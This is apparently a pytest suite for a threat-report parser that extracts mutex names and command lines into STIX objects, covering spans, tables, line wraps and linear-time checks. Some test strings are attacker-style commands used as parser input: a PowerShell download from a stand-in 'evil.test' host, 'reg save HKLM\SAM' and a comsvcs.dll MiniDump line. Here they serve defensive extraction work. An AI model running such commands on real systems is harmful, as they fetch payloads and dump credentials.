"""Report text through Stage 2, reviewable spans, and the real STIX stages."""
from __future__ import annotations

import time
import uuid

import pytest

from api.run_config import captured_env
from models.schemas import EntityType
from pipeline.extraction_scope import offered_types, parse_types
from pipeline.host_artifacts import extract_host_artifacts
from pipeline.orchestrator import Document, RunOptions, run_document
from pipeline.stage2_extraction import discarded_counts, extract_entities
from pipeline.stage3_llm import IoCAssociation, LLMEnrichmentResult, RelationshipExtracted
from pipeline.stage4_stix_mapping import build_stix_bundle, verify_ioc_coverage
from pipeline.stage5_validation import INVALID, VALIDATED, validate_and_export, validate_bundle


@pytest.fixture(autouse=True)
def host_artifacts_on(monkeypatch):
    monkeypatch.setenv("EXTRACT_HOST_ARTIFACTS", "true")


def _host(text):
    return [e for e in extract_entities(text) if e.entity_type.value in {"mutex", "command_line"}]


def _bundle(text):
    return build_stix_bundle(extract_entities(text), LLMEnrichmentResult(), "Host evidence",
                             report_text=text, graph_completion=False)


def test_triggered_mutexes_and_lists_keep_exact_values_and_spans():
    text = (
        "The sample created mutexes: {7D28E457-8B4F-45BC-BF44-A5B37032B46A}, "
        'Global\\UpdateLock, Local\\SessionLock and "Sample Lock".\n'
        "A mutant named 'Sample Lock' was also observed.\n"
        "Mutexes:\n"
        '  - "Another Lock"\n'
        "  - Local\\ListLock\n"
        "\n"
        '  - "An unrelated list"'
    )
    found = _host(text)
    assert [e.value for e in found] == [
        "{7D28E457-8B4F-45BC-BF44-A5B37032B46A}", r"Global\UpdateLock",
        r"Local\SessionLock", "Sample Lock", "Another Lock", r"Local\ListLock",
    ]
    for entity in found:
        assert entity.entity_type == EntityType.MUTEX
        assert all(text[m.start:m.end] == entity.value and entity.value in m.sentence for m in entity.mentions)
    assert len(found[3].mentions) == 2


def test_mutex_prose_functions_and_substrings_do_not_supply_names():
    text = (
        "The mutex is created early and the program uses a mutex to avoid duplicates.\n"
        "The software has a mutex name. The API CreateMutexA is used.\n"
        'CreateMutexA("Global\\OnlyAnApiCall"), antimutex: "False", émutex: "False".\n'
        'The program created mutex "OnlyThisOne".'
    )
    assert [e.value for e in _host(text)] == ["OnlyThisOne"]


@pytest.mark.parametrize("command", [
    'powershell.exe -NoProfile -Command "Write-Output \'Report ready\'"',
    'cmd.exe /c "echo Ready"',
    r"rundll32.exe C:\Lab\sample.dll,DisplayVersion",
    r"reg query HKCU\Software\Example",
    'schtasks.exe /Query /TN "Daily Task"',
    r"certutil -hashfile C:\Lab\sample.txt SHA256",
    "wmic os get Caption",
    """bash -c 'curl -I "https://example.test/health"'""",
    "curl -I https://example.test/",
])
def test_allowlisted_commands_are_literal(command):
    text = f"The report recorded `{command}` before the next step."
    [candidate] = _host(text)
    [mention] = candidate.mentions
    assert candidate.entity_type.value == "command_line" and candidate.value == command
    assert text[mention.start:mention.end] == command and mention.sentence == text


def test_command_prose_and_longer_tokens_are_excluded():
    text = (
        "PowerShell is used to inspect the system.\n"
        "cmd.exe was launched by the user.\n"
        "fakepowershell.exe -NoProfile\n"
        "PowerShell.exe.backup -NoProfile\n"
        "The sample launched cmd.exe /c echo Ready. The command ended normally.\n"
        "cmd.exe /c echo Hello was launched by the user.\n"
    )
    assert [e.value for e in _host(text)] == ["cmd.exe /c echo Ready"]
    assert discarded_counts()["host_artifact_ambiguous"] == 1


def test_only_explicit_wrap_is_joined():
    text = (
        "curl -I \\\n"
        "  --url https://example.test/\n"
        "curl -I\n"
        "  --url https://other.example.test/\n"
        "certutil\n"
        "  -help\n"
    )
    [kept] = _host(text)
    [where] = kept.mentions
    assert kept.value == "curl -I   --url https://example.test/"
    assert text[where.start:where.end] == "curl -I \\\n  --url https://example.test/"
    assert discarded_counts()["host_artifact_ambiguous"] == 2


def test_caps_controls_and_unclosed_quotes_are_reported():
    start = ('mutex: "' + 'x' * 2049 + '"\n'
             'mutex: "Test\u202eName"\n'
             '`powershell -Command "unterminated\n'
             '`cmd /c echo Bad\x00Input`\n')
    small = start + 'mutex: "Sample0"\n'
    assert [e.value for e in _host(small)] == ["Sample0"]
    expected = {"host_artifact_value_cap": 1, "host_artifact_ambiguous": 1,
                "host_artifact_invalid_value": 2}
    assert expected.items() <= discarded_counts().items()
    large = start + "".join(f'mutex: "Sample{n}"\n' for n in range(600))
    found = _host(large)
    assert len(found) == 256 and found[-1].value == "Sample255"
    assert discarded_counts()["host_artifact_report_cap"] == 344


def test_escaped_unicode_patterns_and_case_distinct_stable_ids(tmp_path):
    command = r"""powershell.exe -Command "Write-Output 'C:\Équipe\Notes'" """
    command = command.rstrip()
    text = (
        f"Observed `{command}` twice: `{command}`.\n"
        f"Also observed `{command.replace('Notes', 'notes')}`.\n"
        """The mutexes: "Global\\Café'sLock", "Global\\Café'slock"."""
    )
    bundle = _bundle(text)
    other_run = _bundle(text)
    objects = [o for o in bundle.objects if o.type in {"mutex", "process"}]
    assert len(objects) == len({o.id for o in objects}) == 4
    for observable in objects:
        value = observable.get("command_line") or observable.name
        assert all(text[m["start"]:m["end"]] == value for m in observable["x_ctiparsor_mentions"])
    process = next(o for o in objects if o.get("command_line") == command)
    assert len(process.x_ctiparsor_mentions) == 2
    assert {o.id for o in objects} == {o.id for o in other_run.objects if o.type in {"mutex", "process"}}
    expected_id = uuid.uuid5(uuid.UUID("00abedb4-aa42-466c-9c01-fed23315a9b7"),
                             r"""{"command_line":"powershell.exe -Command \"Write-Output 'C:\\Équipe\\Notes'\""}""")
    assert process.id == f"process--{expected_id}"
    patterns = {o.pattern for o in bundle.objects if o.type == "indicator"}
    assert r"[mutex:name = 'Global\\Café\'sLock']" in patterns
    assert r"""[process:command_line = 'powershell.exe -Command "Write-Output \'C:\\Équipe\\Notes\'"']""" in patterns
    coverage = verify_ioc_coverage(extract_entities(text), bundle, report_text=text)
    assert not coverage["missing_sco"] and not coverage["missing_indicator"]
    validation = validate_and_export(bundle, str(tmp_path / "host.json"))
    assert validation.status == VALIDATED, validation.errors
    assert any("must use UUIDv4" in w and "OpenCTI standard ID" in w for w in validation.warnings)
    foreign_id = "process--" + str(uuid.uuid5(uuid.NAMESPACE_URL, command))
    invalid = validate_bundle(bundle.serialize().replace(process.id, foreign_id), quiet=True)
    assert invalid.status == INVALID and any(foreign_id in error for error in invalid.errors)


def test_off_and_unset_match_and_keep_command_inner_iocs(monkeypatch):
    command = "powershell.exe -Command 'Write-Output hxxps://example[.]test/health'"
    text = f"Observed `{command}` and mutex Global\\Lock."

    def facts() -> set[tuple[str, str]]:
        return {(e.entity_type.value, e.value) for e in extract_entities(text)}

    on = facts()
    assert {("command_line", command), ("mutex", r"Global\Lock")} <= on
    monkeypatch.setenv("EXTRACT_HOST_ARTIFACTS", "false")
    off = facts()
    assert ("file", "powershell.exe") in off and ("url", "https://example.test/health") in off
    assert off == {(kind, value) for kind, value in on if kind not in {"mutex", "command_line"}}
    monkeypatch.delenv("EXTRACT_HOST_ARTIFACTS")
    assert facts() == off
    assert captured_env()["EXTRACT_HOST_ARTIFACTS"] == "false"


def test_scope_and_stage_report_use_document_spans(monkeypatch):
    assert {"mutex", "process"} <= set(offered_types())
    assert captured_env()["EXTRACT_HOST_ARTIFACTS"] == "true"
    text = ('Natural report text about an incident. ' * 135 +
            '\n`cmd /c echo Ready` and mutex "ReportLock".\n' +
            'curl -I\n  --url https://example.test/')
    scope = parse_types(["process"])
    result = run_document(Document(text=text, original_filename="r.txt", extraction_types=scope),
                          RunOptions(disabled=frozenset({"2f"})))
    assert [e.value for e in result.entities] == ["cmd /c echo Ready"]
    [m] = result.entities[0].mentions
    assert m.start == text.index("cmd /c") and text[m.start:m.end] == "cmd /c echo Ready"
    assert not any(o.type in {"mutex", "indicator"} for o in result.bundle.objects)
    stage_2 = next(s for s in result.stage_report() if s["stage"] == "2")
    assert stage_2["host_artifacts"]["discarded"] == {"host_artifact_ambiguous": 1}
    small = run_document(Document(text="A report with no host artifacts.", extraction_types=scope),
                         RunOptions(disabled=frozenset({"2f"})))
    small_2 = next(s for s in small.stage_report() if s["stage"] == "2")
    assert small_2["host_artifacts"] == {"status": "ran", "entities": 0, "discarded": {}}
    capped = run_document(Document(text="`cmd /c echo Ready`\n" * 257, extraction_types=scope),
                          RunOptions(disabled=frozenset({"2f"})))
    capped_2 = next(s for s in capped.stage_report() if s["stage"] == "2")
    assert capped_2["status"] == "degraded"
    assert capped_2["host_artifacts"]["discarded"] == {"host_artifact_report_cap": 1}
    assert len(capped.entities[0].mentions) == 256
    monkeypatch.setenv("EXTRACT_HOST_ARTIFACTS", "false")
    assert not {"mutex", "process"} & set(offered_types())
    assert parse_types(["process"]) == scope


# --- #974 review: hostile shapes, prose boundaries, paths, verbs, tables, case ---

HOSTILE = {
    "mutex_colon_chain": lambda n: "mutex:" * (n // 6),
    "mutex_token_after_trigger": lambda n: "mutex " + "a" * n,
    "mutex_quoted_repeat": lambda n: "mutex: 'a' " * (n // 12),
    "continuation_lines": lambda n: "cmd /c x^\n-a^\n" * (n // 14),
    "backslash_chain": lambda n: "ran " + "cmd\\" * (n // 4) + "x",
    "unclosed_backtick": lambda n: "The actor ran `cmd /c " + '"a ' * (n // 3),
    "table_triggers": lambda n: "| Mutex | " * (n // 12),
    "connector_chain": lambda n: "The actor ran cmd /c x " + "and " * (n // 4),
    "command_without_argument": lambda n: "ran cmd " * (n // 8),
    "verb_chain_non_prose": lambda n: "spawned cmd x " * (n // 14),
    "sentences_of_commands": lambda n: "Ran cmd /c a. " * (n // 14),
    "quoted_path_chain": lambda n: 'ran "C:\\a b\\cmd.exe" /c x. ' * (n // 30),
}


def _best_seconds(text: str, repeats: int) -> float:
    best = float("inf")
    for _ in range(repeats):
        start = time.perf_counter()
        extract_host_artifacts(text)
        best = min(best, time.perf_counter() - start)
    return best


@pytest.mark.parametrize("shape", sorted(HOSTILE))
def test_hostile_shapes_grow_linearly_from_10kb_to_1mb(shape):
    # Linear code grows about 10x per decade of size, a rescan per trigger about
    # 100x. The ratio is asserted, not a wall-clock limit; the floor keeps timer
    # noise on the 10 KB sample from failing a run.
    make = HOSTILE[shape]
    small = _best_seconds(make(10_000), 3)
    medium = _best_seconds(make(100_000), 2)
    assert medium <= 30 * max(small, 0.005), (shape, small, medium)
    large = _best_seconds(make(1_000_000), 1)
    assert large <= 30 * max(medium, 0.005), (shape, medium, large)


def test_single_quoted_mutex_keeps_its_apostrophe():
    text = (
        "The malware creates mutex 'Sample's Lock' at start.\n"
        "The loader checked 'Sample's Lock' before any mutex was created.\n"
    )
    assert [e.value for e in _host(text)] == ["Sample's Lock"]


def test_connector_after_a_verb_command_ends_it_as_ambiguous():
    text = (
        "The actor ran powershell.exe -enc AAA and dropped the file\n"
        "The actor ran `powershell.exe -c \"iwr http://x.test\"` and then waited.\n"
        "The actor ran `wmic process where name='x' and handle=1` on start.\n"
        "The actor ran `cmd /c for /f %i in (list) do echo %i` on start.\n"
        "Command: cmd /c whoami and dir\n"
        "wmic process where name='x' and handle=1\n"
    )
    assert [e.value for e in _host(text)] == [
        'powershell.exe -c "iwr http://x.test"',
        "wmic process where name='x' and handle=1",
        "cmd /c for /f %i in (list) do echo %i",
        "cmd /c whoami and dir",
    ]
    assert discarded_counts()["host_artifact_ambiguous"] == 1


def test_quoted_command_followed_by_prose_is_cut_before_the_prose():
    assert _host('It executed cmd /c "Hello world" and waited for input. Done.\n') == []
    assert discarded_counts()["host_artifact_ambiguous"] == 1


def test_final_full_stop_after_a_verb_command_is_the_boundary():
    text = "The malware ran cmd /c whoami.\nThe next paragraph follows.\ncmd /c dir .\n"
    found = _host(text)
    assert [e.value for e in found] == ["cmd /c whoami"]
    [mention] = found[0].mentions
    assert text[mention.start:mention.end] == "cmd /c whoami"
    assert discarded_counts()["host_artifact_ambiguous"] == 1


def test_full_path_to_a_known_binary_is_part_of_the_value():
    text = (
        "The loader ran C:\\Windows\\System32\\cmd.exe /c whoami\n"
        "The loader ran %SystemRoot%\\System32\\cmd.exe /c whoami.\n"
        "/bin/bash -c 'id'\n"
        'The loader ran "C:\\Program Files\\Tool\\cmd.exe" /c dir\n'
        "The loader ran https://example.test/cmd.exe /c whoami.\n"
        "The sample dropped C:\\Temp\\cmd.exe and waited.\n"
    )
    assert [e.value for e in _host(text)] == [
        "C:\\Windows\\System32\\cmd.exe /c whoami",
        "%SystemRoot%\\System32\\cmd.exe /c whoami",
        "/bin/bash -c 'id'",
        '"C:\\Program Files\\Tool\\cmd.exe" /c dir',
    ]


def test_verbs_that_introduce_a_command_and_the_b4_negatives():
    text = (
        "The actor used powershell.exe -c whoami.\n"
        "The operator uses cmd /c whoami.\n"
        "The loader spawned cmd /c dir.\n"
        "Running cmd /c whoami.\n"
        "PowerShell is used to download the payload.\n"
        "The actor used PowerShell to download the payload.\n"
        "cmd.exe was launched by the user.\n"
    )
    assert [e.value for e in _host(text)] == ["powershell.exe -c whoami", "cmd /c whoami", "cmd /c dir"]


def test_defanged_command_is_pinned_to_the_refanged_report_text():
    # run_document refangs the whole report first; every offset and IoC refers to that text.
    text = 'The loader ran `powershell.exe -c "iwr hxxp://evil[.]test/a.ps1"` at start. The next stage follows.'
    result = run_document(Document(text=text, original_filename="r.txt"),
                          RunOptions(disabled=frozenset({"2f"})))
    values = [e.value for e in result.entities if e.entity_type == EntityType.COMMAND_LINE]
    assert values == ['powershell.exe -c "iwr http://evil.test/a.ps1"']


def test_table_cells_introduced_by_the_trigger():
    text = (
        "| Mutex | Global\\Lock | Owner |\n"
        "| --- | --- | --- |\n"
        '| Mutex name | "Another Lock" | x |\n'
        "| Mutexes | `Sample Lock` | x |\n"
        "| Mutex | {7D28E457-8B4F-45BC-BF44-A5B37032B46A} | x |\n"
        "| Mutex | Lock | x |\n"
        "| The mutex | Global\\Other | x |\n"
    )
    assert [e.value for e in _host(text)] == [
        "Global\\Lock", "Another Lock", "Sample Lock", "{7D28E457-8B4F-45BC-BF44-A5B37032B46A}",
    ]
    assert discarded_counts()["host_artifact_ambiguous"] == 1


def _malware_link_types(text: str, target: str) -> list[str]:
    llm = LLMEnrichmentResult(
        malware_families=["Sample"],
        relationships=[RelationshipExtracted(source_value="Sample", relationship_type="uses",
                                             target_value=target)],
    )
    bundle = build_stix_bundle(extract_entities(text), llm, "Host evidence", report_text=text,
                               graph_completion=False)
    by_id = {o.id: o for o in bundle.objects}
    malware = next(o.id for o in bundle.objects if o.type == "malware")
    return [by_id[o.target_ref].type for o in bundle.objects
            if o.type == "relationship" and o.source_ref == malware and o.relationship_type != "based-on"]


def test_relation_naming_a_literal_in_exact_case_links():
    text = "The malware Sample ran `cmd /c whoami` at start."
    assert _malware_link_types(text, "cmd /c whoami") == ["indicator"]


def test_relation_naming_a_literal_in_other_case_links_when_unique():
    text = "The malware Sample ran `cmd /c whoami` at start."
    assert _malware_link_types(text, "CMD /C WHOAMI") == ["indicator"]
    mutex = 'The malware Sample created mutex "Global\\Lock" at start.'
    assert _malware_link_types(mutex, "global\\lock") == ["indicator"]


def test_relation_naming_a_case_folded_pair_stays_unresolved():
    text = "The malware Sample ran `cmd /c whoami` and later `CMD /C WHOAMI` at start."
    assert _malware_link_types(text, "cmd /c WHOAMI") == []
    assert _malware_link_types(text, "cmd /c whoami") == ["indicator"]


def _indicated_patterns(text: str, ioc: str) -> list[str]:
    llm = LLMEnrichmentResult(
        malware_families=["Sample"],
        ioc_associations=[IoCAssociation(ioc_value=ioc, malware_name="Sample")],
    )
    bundle = build_stix_bundle(extract_entities(text), llm, "Host evidence", report_text=text,
                               graph_completion=False)
    malware = next(o.id for o in bundle.objects if o.type == "malware")
    patterns = {o.id: o.pattern for o in bundle.objects if o.type == "indicator"}
    return [patterns.get(o.source_ref, "") for o in bundle.objects
            if o.type == "relationship" and o.relationship_type == "indicates" and o.target_ref == malware]


def test_ioc_association_naming_a_literal_in_other_case_uses_its_indicator():
    text = "The malware Sample ran `cmd /c whoami` at start."
    assert _indicated_patterns(text, "cmd /c whoami") == ["[process:command_line = 'cmd /c whoami']"]
    assert _indicated_patterns(text, "CMD /C WHOAMI") == ["[process:command_line = 'cmd /c whoami']"]


def test_ioc_association_naming_a_case_folded_pair_is_not_linked():
    text = "The malware Sample ran `cmd /c whoami` and later `CMD /C WHOAMI` at start."
    assert _indicated_patterns(text, "cmd /c WHOAMI") == []


# --- #974 arbitrations: labels, possessives, cut lines, full stops ---


def test_first_argument_ending_with_a_colon_is_a_label_not_an_argument():
    text = (
        "The malware used PowerShell included:\n"
        "The loader ran cmd included: a list follows.\n"
        "The loader ran cmd /s:server\n"
        "The loader ran curl http://x.test/y\n"
        "The loader ran powershell -x:y\n"
        "The loader ran rundll32.exe C:\\Lab\\sample.dll,DisplayVersion\n"
    )
    assert [e.value for e in _host(text)] == [
        "cmd /s:server",
        "curl http://x.test/y",
        "powershell -x:y",
        "rundll32.exe C:\\Lab\\sample.dll,DisplayVersion",
    ]


def test_mutex_possessive_is_not_a_trigger_but_a_spaced_quote_is():
    text = (
        "The mutex's lock 'Other' was checked.\n"
        "The mutex\u2019s lock \u2018Other\u2019 was checked.\n"
        "The malware created mutex 'Global Name' at start.\n"
        "The malware created mutex \u2018Typo Lock\u2019 at start.\n"
    )
    assert [e.value for e in _host(text)] == ["Global Name", "Typo Lock"]


def test_command_running_into_a_continuation_line_is_ambiguous():
    text = (
        "The actor ran rundll32.exe C:\\Windows\\System32\\comsvcs.dll MiniDump\n"
        "%PID% C:\\Users\\Public\\mem.dmp full\n"
        "The actor ran cmd /c dir\n"
        "| findstr x\n"
        "The actor ran cmd /c dir\n"
        "&& echo done\n"
        "The actor ran cmd /c dir\n"
        "> out.txt\n"
        "The actor ran bash -c id\n"
        "$PID x\n"
    )
    assert _host(text) == []
    assert discarded_counts()["host_artifact_ambiguous"] == 5


def test_next_line_that_does_not_continue_the_command_keeps_it():
    text = (
        "The actor ran cmd /c dir\n"
        "C:\\Temp\\x.exe\n"
        "The actor ran cmd /c whoami\n"
        "reg save HKLM\\SAM C:\\x.reg /y\n"
        "- powershell -c whoami\n"
        "The actor ran cmd /c echo\n"
        "%WINDIR%\\system32\\cmd.exe /c x\n"
        "The actor ran bash -c id\n"
        "$HOME/bin/x\n"
        "The actor ran cmd /c net\n"
        "Next it waits.\n"
    )
    assert [e.value for e in _host(text)] == [
        "cmd /c dir",
        "cmd /c whoami",
        "reg save HKLM\\SAM C:\\x.reg /y",
        "powershell -c whoami",
        "cmd /c echo",
        "%WINDIR%\\system32\\cmd.exe /c x",
        "bash -c id",
        "cmd /c net",
    ]


def test_full_stop_after_a_blank_is_an_argument_and_stays_ambiguous():
    text = "The malware ran cmd /c dir .\nThe next paragraph follows.\nThe malware ran cmd /c whoami.\n"
    assert [e.value for e in _host(text)] == ["cmd /c whoami"]
    assert discarded_counts()["host_artifact_ambiguous"] == 1


def test_observable_identity_trims_as_opencti_does():
    from models.schemas import RawEntity
    from pipeline.stage4_stix_mapping import _observable_key

    plain = RawEntity(entity_type=EntityType.COMMAND_LINE, value="cmd /c whoami", context="")
    bom = RawEntity(entity_type=EntityType.COMMAND_LINE, value="cmd /c whoami﻿", context="")
    assert _observable_key(bom) == _observable_key(plain)


def test_setting_off_still_ships_a_stored_command_line(monkeypatch):
    # ADR-0124 decision 1: a row stored while the setting was on, or typed by hand, still ships at a rebuild.
    from models.schemas import RawEntity

    monkeypatch.setenv("EXTRACT_HOST_ARTIFACTS", "false")
    raw = [RawEntity(entity_type=EntityType.COMMAND_LINE, value="cmd /c whoami", context="")]
    bundle = build_stix_bundle(raw, LLMEnrichmentResult(), "Host evidence", graph_completion=False)
    assert [o.command_line for o in bundle.objects if o.type == "process"] == ["cmd /c whoami"]


def test_a_value_repeated_in_two_tables_keeps_each_row_under_its_own_header():
    text = (
        "| Type | Value | Seen in |\n|---|---|---|\n"
        "| IP | 192.0.2.1 | server |\n"
        "| Mutex | Global\\Shared | the loader. Version 2 |\n"
        "\n"
        "| Kind | Name | Role |\n| :--- | --- | ---: |\n"
        "| Mutex | Global\\Shared | the wiper |\n"
    )
    entity, = _host(text)
    assert [m.sentence for m in entity.mentions] == [
        "| Type | Value | Seen in |\n| Mutex | Global\\Shared | the loader. Version 2 |",
        "| Kind | Name | Role |\n| Mutex | Global\\Shared | the wiper |",
    ]
    assert entity.context == entity.mentions[0].sentence
    assert all(text[m.start:m.end] == entity.value for m in entity.mentions)
    assert restored_mentions(entity) == entity.mentions


def restored_mentions(entity):
    from pipeline.object_mentions import mentions_from_json, mentions_to_json

    return mentions_from_json(mentions_to_json(entity.mentions))


def test_a_header_does_not_reach_past_its_table():
    text = ("| Type | Value |\n|---|---|\n| Mutex | Global\\One |\n"
            "The mutex Global\\Two is created.\n"
            "| Mutex | Global\\Three |\n")
    assert [e.context for e in _host(text)] == [
        "| Type | Value |\n| Mutex | Global\\One |", "The mutex Global\\Two is created.", "| Mutex | Global\\Three |"]


def test_a_command_in_a_table_cell_keeps_its_header():
    text = "| Command | Stage |\n|---|---|\n| `cmd /c whoami` | discovery |\n"
    entity, = _host(text)
    assert entity.context == "| Command | Stage |\n| `cmd /c whoami` | discovery |"


@pytest.mark.parametrize("text, value", [
    ("checks for the hardcoded mutex value {99ed2fc7-0fdc-42ef-8b82-78d1c7c554e3} and exits.",
     "{99ed2fc7-0fdc-42ef-8b82-78d1c7c554e3}"),
    ("The binary creates a mutex with the name “OnlyOnce” to run once.", "OnlyOnce"),
    ("'Host ID': b'Loader', 'Mutex': b'mKsWHTbK', 'Path': b'-'", "mKsWHTbK"),
    ('  "Mutex": "Global\\Lock",', "Global\\Lock"),
    ("\u00a0 Mutex: Global\\Lock\u00a0", "Global\\Lock"),
])
def test_wordings_that_real_reports_use(text, value):
    entity, = _host(text)
    assert entity.value == value
    mention, = entity.mentions
    assert text[mention.start:mention.end] == value


@pytest.mark.parametrize("text", [
    "'Use a mutex': True, 'Offline keylogger': True}",
    "Mutex: nan",
    '"Mutex": "-", "Path": "C:\\x"',
    '"Mutex": true, "Path": "C:\\x"',
    "The key is the hardcoded mutex value] and is set.",
    "The mutex value is read, then 'compared' to a list.",
])
def test_a_configuration_key_or_a_plain_sentence_is_no_mutex_name(text):
    assert _host(text) == []


@pytest.mark.parametrize("line, rule", [
    ("|---|---|", True), ("--- | :---: ", True), ("\t| :--- |---:|", True), ("|---|", True),
    ("|--|--|", False), ("|---||", False), ("|", False), ("||", False), ("| a |---|", False), ("|-:-|---|", False),
])
def test_the_rule_under_a_table_header(line, rule):
    from pipeline.host_artifacts import _table_rule

    assert _table_rule(line) is rule
